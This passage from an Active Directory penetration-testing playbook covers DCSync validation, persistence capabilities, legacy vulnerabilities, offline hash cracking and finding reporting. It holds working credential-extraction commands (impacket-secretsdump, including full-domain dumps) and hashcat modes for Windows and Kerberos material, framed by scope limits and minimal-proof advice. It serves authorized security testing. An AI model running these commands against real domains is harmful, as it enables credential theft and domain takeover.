</code></pre></td><td><pre><code>certutil -user -store My
</code></pre></td></tr></tbody></table>

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>certutil -store My
</code></pre></td></tr></tbody></table>

**Interpretation**

For each certificate, map subject/SAN, EKUs, validity, private-key availability and identity mapping. `HasPrivateKey=True` does not automatically mean the key is exportable or usable by the current process.

**If unsuccessful**

No relevant certificate in the tested store/context. Continue AD CS enrollment analysis rather than searching arbitrary private-key files without scope.

**Additional evidence**

* store/location
* subject/SAN
* issuer/CA
* thumbprint
* EKUs/application policies
* validity period
* private-key presence/exportability if explicitly tested
* mapped AD identity

**Finding logic**

A certificate existing on its intended host is not a finding. Unintended read/export access, weak private-key protection or a certificate that enables privilege beyond the host/user boundary can be reportable.

**Next**

* [AD-CERT-01](active-directory-penetration-testing-playbook.md#ad-cert-01) — determine PKINIT/Schannel use and mapping
* [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) — tag the certificate credential and identity
* [AD-PERSIST-02](active-directory-penetration-testing-playbook.md#ad-persist-02) only when persistence implications need to be documented

**Alternative branch**

* Continue remote-execution/domain-dominance decision tree

### 25. Remote execution: prove, do not over-execute <a href="#id-25-remote-execution-prove-do-not-over-execute" id="id-25-remote-execution-prove-do-not-over-execute"></a>

Once administrative access is established, prefer the execution mechanism that is least disruptive and easiest to attribute/clean. The goal is usually to prove the access boundary, not deploy a payload.

| Method                | Typical prerequisite                      | Operational consideration                            |
| --------------------- | ----------------------------------------- | ---------------------------------------------------- |
| WinRM                 | WinRM enabled + allowed admin/user        | Clean PowerShell remoting; constrained by policy/JEA |
| WMI                   | DCOM/RPC + local admin                    | Creates remote process; firewall/DCOM sensitive      |
| SMB service execution | SMB + Service Control Manager admin       | Creates/transiently modifies a service               |
| Scheduled task        | Task Scheduler RPC rights                 | Creates task artifact                                |
| RDP                   | Interactive logon right + RDP             | Human-visible session; may affect users              |
| MSSQL xp\_cmdshell    | SQL sysadmin + feature enabled/enableable | Changes SQL configuration if enabled for test        |

### 26. Domain replication and domain-dominance primitives <a href="#id-26-domain-replication-and-domain-dominance-primitives" id="id-26-domain-replication-and-domain-dominance-primitives"></a>

#### AD-DOM-01 — DCSync rights validation <a href="#ad-dom-01-dcsync-rights-validation" id="ad-dom-01-dcsync-rights-validation"></a>

**Status:** `CURRENT`

**Entry state:** S7–S9\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `HIGH`

**Goal**

Determine whether the controlled principal has directory replication rights sufficient to request password replication data.

**Prerequisites**

Effective replication rights on the domain naming context, reachable DRS RPC and a named test account. Inspect Replicating Directory Changes and Replicating Directory Changes All; filtered-set behavior can add conditions.

**Commands**

_Targeted proof_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-secretsdump -just-dc-user '&#x3C;authorized_test_account>' '&#x3C;domain>/&#x3C;user>:&#x3C;password>@&#x3C;dc_fqdn>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter     | Meaning                                                                                             |
| ------------- | --------------------------------------------------------------------------------------------------- |
| -just-dc-user | Restrict DRS replication request to a single named account instead of dumping the entire directory. |

**Interpretation**

Successful replication of a single approved account proves DCSync capability. Avoid a full `-just-dc` dump unless the engagement explicitly needs it.

**If unsuccessful**

The principal lacks required replication rights, DRS path is blocked, or authentication context is insufficient.

**Finding logic**

Unintended DCSync capability is generally critical because it can expose domain credential material without code execution on a DC.

**Next**

* Stop after minimum proof unless full credential-impact validation is explicitly required
* Identify the ACE/group granting replication rights
* Preserve targeted evidence

**Alternative branch**

* Return to ACL/domain-object control and other tier-0 paths

**Reference**

* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)

#### AD-DOM-02 — Full-domain credential collection <a href="#ad-dom-02-full-domain-credential-collection" id="ad-dom-02-full-domain-credential-collection"></a>

**Status:** `CURRENT`

**Entry state:** S9\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `HIGH` — full-domain credential collection

**Goal**

If DC administrative compromise is already proven and extraction is explicitly in scope, obtain directory credential material through an approved remote/offline method.

**Prerequisites**

A justified full-domain collection requirement and effective replication rights for the shown method. Offline database extraction is a separate workflow.

**Commands**

_Remote method only when approved_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-secretsdump '&#x3C;domain>/&#x3C;admin>:&#x3C;password>@&#x3C;dc_fqdn>' -just-dc
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                                                                                                     |
| --------- | --------------------------------------------------------------------------------------------------------------------------- |
| -just-dc  | Limit extraction to directory data. DRSUAPI is the default in this example; -use-vss selects a different collection method. |

**Interpretation**

Directory hashes/keys prove full credential compromise. At this point additional escalation is usually unnecessary; move to impact/reporting.

**If unsuccessful**

Use the failure to identify protections/permissions rather than trying multiple disruptive extraction approaches by default.

**Finding logic**

A path that allowed an initially low-privileged actor to reach this stage is the main finding; “NTDS dumped” is impact evidence.

**Next**

* Stop uncontrolled credential collection
* Document affected scope and reset/remediation implications

**Alternative branch**

* If domain control is otherwise proven, do not force an extraction solely for completeness

### 27. Ticket forging and persistence <a href="#id-27-ticket-forging-and-persistence" id="id-27-ticket-forging-and-persistence"></a>

Persistence techniques belong in the playbook because compromise assessment is incomplete if long-lived trust material is ignored. In a normal penetration test, **demonstrate prerequisites and impact rather than leaving persistence**. Forged tickets, certificate trust, replication-based changes and LSASS/DC modifications have very different prerequisites and cleanup implications; treat them as separate capabilities rather than interchangeable “persistence”.

#### AD-PERSIST-01 — Golden ticket prerequisite validation <a href="#ad-persist-01-golden-ticket-prerequisite-validation" id="ad-persist-01-golden-ticket-prerequisite-validation"></a>

**Status:** `CURRENT`

**Entry state:** S9\
**Result type:** `ACCESS`\
**Risk of execution:** `LOW` for existing-evidence review; `HIGH` for live forging

**Goal**

Understand whether compromise of the `krbtgt` key plus the domain SID would permit forged TGTs.

**Prerequisites**

Attributable current krbtgt key material and correct domain identity. Record key version and encryption type; do not imply that a specific forged ticket has been accepted without testing it.

**Commands**

_Prerequisite inventory only_

Record the domain SID and whether current `krbtgt` key material was legitimately obtained during the approved test. Do not forge a ticket by default.

**Interpretation**

Possession of the relevant current `krbtgt` key and domain context establishes compromise of the ticket-signing trust. A particular accepted forged TGT still depends on valid account/PAC and current KDC/service validation conditions. A live forged ticket is usually unnecessary once those prerequisites are proven.

**If unsuccessful**

Without the correct `krbtgt` material, this persistence path is unavailable.

**Finding logic**

Exposure of `krbtgt` material means domain-wide Kerberos trust is compromised and normally requires a controlled double reset during remediation.

**Next**

* Move to report/incident-style remediation guidance
* Only forge a test ticket if explicitly required by scope

**Alternative branch**

* Other persistence classes should not be tested merely to “have one”

#### AD-PERSIST-02 — Certificate-based persistence and Golden Certificate prerequisites <a href="#ad-persist-02-certificate-based-persistence-and-golden-certificate-prerequisites" id="ad-persist-02-certificate-based-persistence-and-golden-certificate-prerequisites"></a>

**Status:** `CURRENT`

**Entry state:** S6 or S9\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `LOW` for existing-evidence review; `HIGH` for key export or forging

**Goal**

Determine whether long-lived authentication certificates or CA private-key compromise could survive password resets, and whether compromise of a CA signing private key would create Golden Certificate capability.

**Prerequisites**

An existing authentication certificate/private key or independently established access to a trusted CA signing key.

**Commands**

Use [AD-CERT-01](active-directory-penetration-testing-playbook.md#ad-cert-01) for certificate inspection and [AD-CERT-02](active-directory-penetration-testing-playbook.md#ad-cert-02) for host-store discovery. Record issuer, serial, validity, mapping, key access and revocation behavior once; reference that evidence here.

**Interpretation**

A valid authentication certificate/private key can remain usable until expiry, revocation or mapping changes. Compromise of the CA signing private key is substantially broader: it creates **Golden Certificate** capability, allowing certificates to be forged under an already trusted CA until that trust/key material is remediated.

**If unsuccessful**

Certificate cannot authenticate under current mapping/protection or has been revoked/expired.

**Finding logic**

Severity follows the mapped identity and trust scope. A compromised CA signing key can be critical; a single low-privilege user certificate is not automatically a critical finding.

**Next**

* Record certificate identity/serial/validity
* Coordinate revocation/CA remediation
* Do not issue additional persistence certificates

**Alternative branch**

* No further persistence action required

**Reference**

* [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

#### 27.1 Persistence and forged-credential capability matrix <a href="#id-27-1-persistence-and-forged-credential-capability-matrix" id="id-27-1-persistence-and-forged-credential-capability-matrix"></a>

The following items are **coverage targets, not a checklist of payloads to deploy**. In production testing, proving the prerequisite secret/right is normally sufficient.

| Capability                                           | Required control/material                                                                                      | What it proves                                                                                     | Default pentest proof                                                                                                           |
| ---------------------------------------------------- | -------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------- |
| Direct privileged-group membership / ACL persistence | Write rights on the privileged group/object or its DACL/owner                                                  | Durable directory privilege can be granted                                                         | Prove effective right; avoid leaving membership/ACE changes                                                                     |
| Golden Ticket                                        | Current `krbtgt` long-term key + domain SID                                                                    | Arbitrary forged TGT capability for that domain                                                    | [AD-PERSIST-01](active-directory-penetration-testing-playbook.md#ad-persist-01) prerequisite evidence                           |
| Silver Ticket                                        | Target service/computer long-term key + correct SPN/domain context                                             | Forged service ticket capability limited to the affected service/security context                  | Record key/SPN prerequisite; live forge only if required                                                                        |
| Diamond Ticket                                       | A legitimate Kerberos ticket plus the relevant long-term key needed to decrypt/modify/re-sign the ticket/PAC   | A legitimate-base ticket can be modified while retaining normal ticket structure                   | Prerequisite evidence; lab/explicit approval for live use                                                                       |
| Sapphire Ticket                                      | Legitimate ticket flow plus the S4U2Self/U2U/PAC-substitution prerequisites and required key/context           | Privileged PAC data can be inserted into a legitimate-base ticket under specific conditions        | Conceptual/prerequisite validation unless explicitly required                                                                   |
| Golden Certificate                                   | CA signing private key and an AD authentication path trusting that CA                                          | Arbitrary trusted authentication-certificate forging capability                                    | [AD-PERSIST-02](active-directory-penetration-testing-playbook.md#ad-persist-02); do not mint extra persistence certs by default |
| DCShadow                                             | Ability to register/operate a rogue DC representation and perform the required replication/metadata operations | Directory changes can be introduced through the replication model rather than ordinary LDAP writes | Document prerequisite rights; do not execute on production by default                                                           |
| DSRM persistence                                     | DSRM credential plus a configuration/logon path that permits it to be useful outside recovery-only intent      | DC-local administrative fallback can remain usable independently of normal domain passwords        | Inspect configuration/credential exposure only                                                                                  |
| Skeleton Key                                         | Ability to modify DC authentication behavior in LSASS memory                                                   | Alternate-password authentication can be introduced on a DC                                        | Legacy/in-memory concept; do not deploy in normal pentests                                                                      |
| Custom SSP / authentication package                  | Administrative ability to register/load code in LSASS authentication processing                                | Credential interception or alternate authentication logic could persist                            | Prove administrative prerequisite, not deployment                                                                               |

**Decision rule**

If Domain/Enterprise Admin, DC code execution, CA private-key access or `krbtgt` material is already demonstrated, additional persistence mechanisms rarely add report value. Record the additional **capabilities implied by the obtained control**, then stop unless the scope explicitly requires a persistence-resilience exercise.

### 28. Legacy and version-specific vulnerabilities <a href="#id-28-legacy-and-version-specific-vulnerabilities" id="id-28-legacy-and-version-specific-vulnerabilities"></a>

Keep this chapter separate from normal AD methodology. First prove that the affected product/version/configuration exists and that vendor mitigations are absent. Many historic AD vulnerabilities are no longer realistic on maintained estates, and running old exploit scripts blindly creates noise and risk.

| Issue                                          | Gate before testing                                                                           | Preferred proof                                                                                                                                                                 |
| ---------------------------------------------- | --------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| MS14-068                                       | Very old unpatched Windows Server/Kerberos environment                                        | Patch/version/config evidence before any crafted ticket                                                                                                                         |
| MS14-025 GPP                                   | Historical cpassword files may persist even on patched systems                                | Read-only SYSVOL search                                                                                                                                                         |
| MS17-010 EternalBlue                           | SMBv1 + vulnerable OS/patch state                                                             | Safe NSE/version validation before exploit                                                                                                                                      |
| CVE-2020-1472 Zerologon                        | Unpatched/unenforced Netlogon state                                                           | Non-destructive scanner first; exploit only explicit                                                                                                                            |
| CVE-2020-0796 SMBGhost                         | Affected SMB 3.1.1 Windows build                                                              | Version/patch validation                                                                                                                                                        |
| PrintNightmare                                 | Print Spooler + vulnerable patch/config state                                                 | Scanner/read-only RPC validation                                                                                                                                                |
| noPac                                          | Affected KDC/SAM account rename behavior and patch state                                      | Scanner before exploit                                                                                                                                                          |
| CVE-2022-26923 Certifried                      | Affected AD CS/DC certificate mapping state                                                   | Patch/config validation; modern strong mapping changes assumptions                                                                                                              |
| ProxyShell/ProxyNotShell                       | Affected Exchange build and patch state                                                       | Version/patch validation; isolate from core AD flow                                                                                                                             |
| PrivExchange / CVE-2019-0686 and CVE-2019-0724 | Legacy on-prem Exchange configuration/patch state plus relay-relevant Exchange AD permissions | Patch/version and permission/relay posture before any historical PoC                                                                                                            |
| CVE-2025-53779 BadSuccessor                    | Windows Server 2025 dMSA environment plus vulnerable patch state/permissions                  | Patch state + [AD-DMSA-01](active-directory-penetration-testing-playbook.md#ad-dmsa-01) read-only dMSA/container ACL review; do not assume the pre-patch direct escalation path |

#### 28.1 Zerologon <a href="#id-28-1-zerologon" id="id-28-1-zerologon"></a>

Treat a positive scanner as a critical candidate. The classic exploitation flow can alter a DC machine account credential and can disrupt the domain if cleanup fails. Do not execute it simply to prove severity when a non-destructive validated scanner plus patch evidence is sufficient.

#### 28.2 GPP cpassword <a href="#id-28-2-gpp-cpassword" id="id-28-2-gpp-cpassword"></a>

Unlike many legacy CVEs, old GPP XML may remain in SYSVOL years after the original patch because the patch prevents creation of new password-bearing preferences but does not magically remove existing files. Keep this read-only check in normal coverage.

### 29. Hash and credential-material cracking <a href="#id-29-hash-and-credential-material-cracking" id="id-29-hash-and-credential-material-cracking"></a>

#### AD-CRACK-01 — Offline cracking decision <a href="#ad-crack-01-offline-cracking-decision" id="ad-crack-01-offline-cracking-decision"></a>

**Status:** `CURRENT`

**Entry state:** S6\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `LOW` to the target environment

**Goal**

Crack only material whose cleartext recovery will answer an engagement question: password quality, reuse, or privilege escalation. First identify the format exactly; similar-looking Windows/Kerberos artifacts are not interchangeable.

**Prerequisites**

Attributable offline-verifiable material, an exact format and an agreed compute/time/wordlist budget.

**Commands**

_NT hash — Hashcat names mode 1000 `NTLM`_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>hashcat -m 1000 nt-hashes.txt '&#x3C;wordlist>'
</code></pre></td></tr></tbody></table>

_LM_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>hashcat -m 3000 lm.txt '&#x3C;wordlist>'
</code></pre></td></tr></tbody></table>

_NetNTLMv1_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>hashcat -m 5500 netntlmv1.txt '&#x3C;wordlist>'
</code></pre></td></tr></tbody></table>

_NetNTLMv2_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>hashcat -m 5600 netntlmv2.txt '&#x3C;wordlist>'
</code></pre></td></tr></tbody></table>

_MS Cache 2 / DCC2_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>hashcat -m 2100 dcc2.txt '&#x3C;wordlist>'
</code></pre></td></tr></tbody></table>

_AS-REP etype 23_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>hashcat -m 18200 asrep.txt '&#x3C;wordlist>'
</code></pre></td></tr></tbody></table>

_Kerberoast TGS etype 23 / RC4_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>hashcat -m 13100 tgs-etype23.txt '&#x3C;wordlist>'
</code></pre></td></tr></tbody></table>

_Kerberos TGS etype 17 / AES128_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>hashcat -m 19600 tgs-etype17.txt '&#x3C;wordlist>'
</code></pre></td></tr></tbody></table>

_Kerberos TGS etype 18 / AES256_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>hashcat -m 19700 tgs-etype18.txt '&#x3C;wordlist>'
</code></pre></td></tr></tbody></table>

_Timeroast / MS SNTP_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>hashcat -m 31300 --username timeroast.hashes '&#x3C;wordlist>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                                                                                                      |
| --------- | ---------------------------------------------------------------------------------------------------------------------------- |
| -m        | Hashcat hash mode. Verify against the exact captured prefix using `hashcat --example-hashes` or current documentation.       |
| –username | Tell Hashcat that the input includes a username/account prefix; required by the Timeroast project’s documented Hashcat flow. |

**Interpretation**

Recovered cleartext becomes a credential only after it is tied back to the correct principal/source artifact. Record the originating artifact and never lose the link between cracked password and identity. DCC2/MS Cache 2 and NetNTLM challenge/response material are offline password-verification formats; they are not NT hashes that can simply be passed directly for normal pass-the-hash authentication.

**If unsuccessful**

“Not cracked” does not mean a strong password; it means the selected attack, masks/rules/wordlist and allotted effort did not recover it. Record the effort rather than converting a cracking failure into a security conclusion.

**Additional evidence**

* material type/mode
* principal and source artifact
* cracking strategy and runtime/effort
* recovered cleartext in protected credential storage
* validation result

**Finding logic**

Report weak/reused passwords and the account/configuration that exposed offline-verifiable material, not “Hashcat cracked a hash”.

**Next**

* [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01)
* Password reuse analysis within scope

**Alternative branch**

* Record effort/time/strategy and continue other attack paths

**Operational notes**

* For unusual formats, verify the current Hashcat mode rather than copying a number from historical notes.
* `$sccm$aes128$...` PXE/SCCM material is tooling-specific. Use the SCCM/PXE tool’s current conversion/cracking guidance; do not invent a stock Hashcat mode when the current tooling does not define one.
* Modern Kerberos estates may yield AES-encrypted ticket material; do not assume every roastable TGS will be RC4/etype 23.

#### 29.1 Common format recognition <a href="#id-29-1-common-format-recognition" id="id-29-1-common-format-recognition"></a>

| Material                    | Typical prefix/shape                               | Hashcat / use                                                           |
| --------------------------- | -------------------------------------------------- | ----------------------------------------------------------------------- |
| NT hash                     | 32 hexadecimal characters                          | Mode 1000; pass-the-hash where NTLM is accepted; offline password audit |
| LM hash                     | 32 hexadecimal characters, often paired with NT    | Mode 3000; legacy/weak credential format                                |
| NetNTLMv1                   | NTLM challenge/response form                       | Mode 5500; offline crack/relay context, not pass-the-hash               |
| NetNTLMv2                   | `user::domain:challenge:response:blob`-style       | Mode 5600; offline crack or live relay, not pass-the-hash               |
| DCC2 / MS Cache 2           | `$DCC2$10240#...`                                  | Mode 2100; offline cracking only                                        |
| AS-REP etype 23             | `$krb5asrep$23$...`                                | Mode 18200; offline cracking                                            |
| TGS etype 23                | `$krb5tgs$23$...`                                  | Mode 13100; offline cracking                                            |
| TGS etype 17                | `$krb5tgs$17$...`                                  | Mode 19600; offline cracking                                            |
| TGS etype 18                | `$krb5tgs$18$...`                                  | Mode 19700; offline cracking                                            |
| Timeroast / MS SNTP         | `$sntp-ms$...`                                     | Mode 31300 with `--username`; offline cracking                          |
| SCCM/PXE protected material | `$sccm$aes128$...` in tooling that emits this form | Follow the producing SCCM/PXE tool’s current cracking/export guidance   |
| ccache/kirbi                | Kerberos credential file                           | Pass-the-ticket / Kerberos authentication                               |
| PFX/P12                     | PKCS#12 certificate + private key                  | Certificate authentication                                              |
| DPAPI blob/master key       | Windows DPAPI structures                           | Decrypt protected user/machine secrets with prerequisite keys           |

### 30. What is a finding vs. evidence? <a href="#id-30-what-is-a-finding-vs-evidence" id="id-30-what-is-a-finding-vs-evidence"></a>

| Observation                                   | Usually                          | Promote when                                                                       |
| --------------------------------------------- | -------------------------------- | ---------------------------------------------------------------------------------- |
| SMB signing not required                      | Configuration weakness/candidate | NTLM is realistically available and relay impact exists or policy requires signing |
| SPN on service account                        | Normal configuration             | Weak password/excessive privilege/RC4 creates exploitable path                     |
| AS-REP roastable account                      | Finding                          | Pre-auth disabled; severity increases with crack/privilege                         |
| GenericWrite on ordinary object               | Primitive                        | Crosses trust boundary or enables material privilege                               |
| GenericAll on Domain Admins-equivalent object | Finding                          | Effective and reachable by low-trust principal                                     |
| LAPS deployed                                 | Control                          | Read rights are overbroad or LAPS password is exposed/reused                       |
| AD CS exists                                  | Architecture                     | Template/CA/endpoint condition is exploitable                                      |
| BloodHound path                               | Analytical evidence              | Each underlying edge is validated and path is achievable                           |
| Admin access on one workstation               | Access                           | Unexpected privilege/reuse/tier crossing explains why it was obtained              |
| DCSync right                                  | Critical primitive/finding       | Granted to unintended principal and validated                                      |
| Captured NetNTLMv2                            | Credential material              | Capture/relay is caused by insecure name resolution/coercion and has impact        |

### 31. Reporting workflow <a href="#id-31-reporting-workflow" id="id-31-reporting-workflow"></a>

For every reportable issue, separate **root cause**, **evidence**, **attack path** and **impact**. This prevents a report from becoming a list of tool output.

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
2
3
4
5
6
7
8
9
10
11
12
13
14
15
16
17
18
19
20
21
22
23
24
25
26
27
28
29
30
</code></pre></td><td><pre><code>## AD-XX — &#x3C;finding title>

### Severity
&#x3C;Critical / High / Medium / Low / Informational>

### Affected assets / principals
- &#x3C;object or host>

### Root cause
&#x3C;What is configured incorrectly and where.>

### Evidence
- &#x3C;exact observation>
- &#x3C;relevant object DN / ACL / policy / template / protocol setting>
- &#x3C;minimal command/output reference>

### Attack path
1. Initial state: &#x3C;low privilege / network only / compromised workstation>
2. &#x3C;validated primitive>
3. &#x3C;credential or access gained>
4. &#x3C;resulting privilege>

### Impact
&#x3C;What the demonstrated path allows in business/security terms.>

### Recommendation
&#x3C;Fix root cause first; include hardening that breaks the demonstrated path.>

### Retest
&#x3C;Exact condition that must no longer be true.>
</code></pre></td></tr></tbody></table>

#### 31.1 Attack path example structure <a href="#id-31-1-attack-path-example-structure" id="id-31-1-attack-path-example-structure"></a>

| Step                                                   | Evidence needed                                                                    |
| ------------------------------------------------------ | ---------------------------------------------------------------------------------- |
| Ordinary domain user controls the Helpdesk group DACL  | Effective ACE, trustee SID, target DN and nested-membership context.               |
| Controlled test user gains Helpdesk membership         | Approved modification and resulting effective membership/access.                   |
| Helpdesk can retrieve SRV01’s LAPS secret              | Computer identity, read/decryption rights and protected credential reference.      |
| That credential grants local administrative access     | A host-specific minimal access proof.                                              |
| A privileged domain session is present                 | Session observation only; do not yet claim credential extraction or Tier-0 access. |
| A privileged credential is actually exposed and usable | Attributed extraction/access evidence and a separate minimal validation.           |

Split root findings when they have independently actionable causes: excessive DACL delegation, excessive LAPS read scope and privileged-session/tier separation. Do not promote session presence alone into proven domain compromise.

#### 31.2 Coverage record <a href="#id-31-2-coverage-record" id="id-31-2-coverage-record"></a>

Maintain one row per technique, identity and meaningful target scope. A global checkbox for “AD CS tested” is not evidence that every template/endpoint or ESC branch was assessed.

| Technique                                                                 | Target / identity         | Status      | Evidence / limitation | Next action |
| ------------------------------------------------------------------------- | ------------------------- | ----------- | --------------------- | ----------- |
| [AD-SMB-02](active-directory-penetration-testing-playbook.md#ad-smb-02)   | Selected host / anonymous | NOT\_TESTED | —                     | —           |
| [AD-ADCS-03](active-directory-penetration-testing-playbook.md#ad-adcs-03) | CA + template / test user | NOT\_TESTED | —                     | —           |

Use `TESTED_FINDING`, `TESTED_NO_FINDING`, `PREREQUISITES_REVIEWED`, `BLOCKED`, `INCONCLUSIVE`, `NOT_TESTED` or `NOT_APPLICABLE`. Include the reason for the last five states. Do not equate `PREREQUISITES_REVIEWED` with an executed exploitation proof.

### 32. End-to-end operational checklist <a href="#id-32-end-to-end-operational-checklist" id="id-32-end-to-end-operational-checklist"></a>

| Area                 | Completion criterion                                                                                                                                                              |
| -------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Scope                | Targets, domains, excluded systems, credentials, password attack rules and exploitation limits recorded                                                                           |
| Discovery            | Reachable hosts, AD-relevant ports and adjacent management/application surfaces mapped                                                                                            |
| DNS                  | Domain, DCs, KDCs and GC identified                                                                                                                                               |
| SMB                  | Signing, SMBv1 and anonymous access assessed                                                                                                                                      |
| LDAP                 | RootDSE and anonymous bind assessed                                                                                                                                               |
| Users                | Candidate/valid usernames built with source attribution                                                                                                                           |
| Kerberos             | Username enumeration, AS-REP, Timeroast, service-account/SPN and applicable relay paths assessed                                                                                  |
| Passwords            | Lockout/FGPP known before any spray                                                                                                                                               |
| Relay                | NTLM and applicable Kerberos relay prerequisites/protections assessed                                                                                                             |
| Coercion             | Only allow-listed targets checked                                                                                                                                                 |
| Credential inventory | Every password/hash/ticket/PFX/DPAPI secret recorded with source                                                                                                                  |
| Authenticated LDAP   | Users/groups/computers/privileged identities inventoried                                                                                                                          |
| BloodHound           | Graph collected and owned principals/hosts marked                                                                                                                                 |
| Shares               | Readable/writable shares and SYSVOL reviewed                                                                                                                                      |
| ACL                  | Outbound control edges validated                                                                                                                                                  |
| GPO                  | Sensitive GPO and link control reviewed                                                                                                                                           |
| Delegation           | Unconstrained/constrained/RBCD reviewed                                                                                                                                           |
| AD CS                | CA/templates/endpoints/ACLs reviewed                                                                                                                                              |
| SCCM                 | Site systems/PXE/NAA/RBAC plus RECON/CRED/ELEVATE/EXEC/TAKEOVER classes reviewed if present                                                                                       |
| MSSQL                | Integrated auth/roles/links reviewed if present                                                                                                                                   |
| LAPS                 | Read delegation and host scope reviewed                                                                                                                                           |
| gMSA/dMSA            | Managed-password readers, dMSA/container control and service privilege reviewed where applicable                                                                                  |
| Trusts               | Direction/type/SID filtering/selective auth mapped                                                                                                                                |
| Host access          | Remote admin paths mapped                                                                                                                                                         |
| Local privilege      | Token/service/task/path plus UAC/AppLocker/WDAC policy reviewed on compromised hosts                                                                                              |
| Credentials on hosts | Files/config, SAM/LSA/LSASS/DPAPI/tickets/certificates only as needed                                                                                                             |
| Tier 0               | DCSync/DA/DC control stopped at minimum proof                                                                                                                                     |
| Persistence          | Golden/Silver/Diamond/Sapphire tickets, Golden Certificate, DCShadow/DSRM/SSP/Skeleton-Key prerequisites considered as applicable; no persistence left unless explicitly required |
| Cleanup              | Accounts, ACLs, RBCD, certs, files, services/tasks restored/removed                                                                                                               |
| Report               | Root cause + evidence + attack path + remediation + retest for every finding                                                                                                      |
| Negative coverage    | Tested-without-finding matrix completed                                                                                                                                           |

### 33. Quick branch index <a href="#id-33-quick-branch-index" id="id-33-quick-branch-index"></a>

| You have / observed                               | Go to                                                                                                                    |
| ------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------ |
| Only an IP range                                  | 2 → 3 → 4 → 5                                                                                                            |
| Domain name but no creds                          | 3 → 4 → 5 → 6 → 7                                                                                                        |
| Valid username                                    | 6 / [AD-PASS-01](active-directory-penetration-testing-playbook.md#ad-pass-01)                                            |
| DC reachable, no credentials, NTP path in scope   | [AD-KRB-03](active-directory-penetration-testing-playbook.md#ad-krb-03)                                                  |
| `$sntp-ms$...` material                           | [AD-CRACK-01](active-directory-penetration-testing-playbook.md#ad-crack-01) / mode 31300                                 |
| AS-REP hash                                       | 29 then 9 if cracked                                                                                                     |
| NetNTLM capture                                   | 8 for relay or 29 for cracking                                                                                           |
| WebClient/WebDAV or Kerberos relay prerequisite   | [AD-KRB-RELAY-01](active-directory-penetration-testing-playbook.md#ad-krb-relay-01)                                      |
| Cleartext password                                | 9 → 10 → 11–19                                                                                                           |
| NT hash                                           | [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) → 20                                           |
| AES key                                           | 24 — AES-key conversion                                                                                                  |
| TGT/ccache/kirbi                                  | 24 → [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01)                                           |
| PFX                                               | [AD-CERT-01](active-directory-penetration-testing-playbook.md#ad-cert-01)                                                |
| WriteDACL/GenericAll/GenericWrite                 | 12                                                                                                                       |
| Write KeyCredentialLink                           | [AD-ACL-03](active-directory-penetration-testing-playbook.md#ad-acl-03)                                                  |
| Write computer object / AllowedToAct              | [AD-ACL-04](active-directory-penetration-testing-playbook.md#ad-acl-04)                                                  |
| Unconstrained delegation host                     | [AD-DELEG-02](active-directory-penetration-testing-playbook.md#ad-deleg-02)                                              |
| Constrained delegation principal                  | [AD-DELEG-03](active-directory-penetration-testing-playbook.md#ad-deleg-03)                                              |
| AD CS vulnerable candidate                        | 15 and validate exact ESC condition                                                                                      |
| LAPS read                                         | [AD-LAPS-01](active-directory-penetration-testing-playbook.md#ad-laps-01) → target host access                           |
| gMSA read                                         | [AD-GMSA-01](active-directory-penetration-testing-playbook.md#ad-gmsa-01) → privilege map                                |
| Windows Server 2025 dMSA present                  | [AD-DMSA-01](active-directory-penetration-testing-playbook.md#ad-dmsa-01)                                                |
| SQL login                                         | 17                                                                                                                       |
| Local admin                                       | 21 → 22/23 as necessary                                                                                                  |
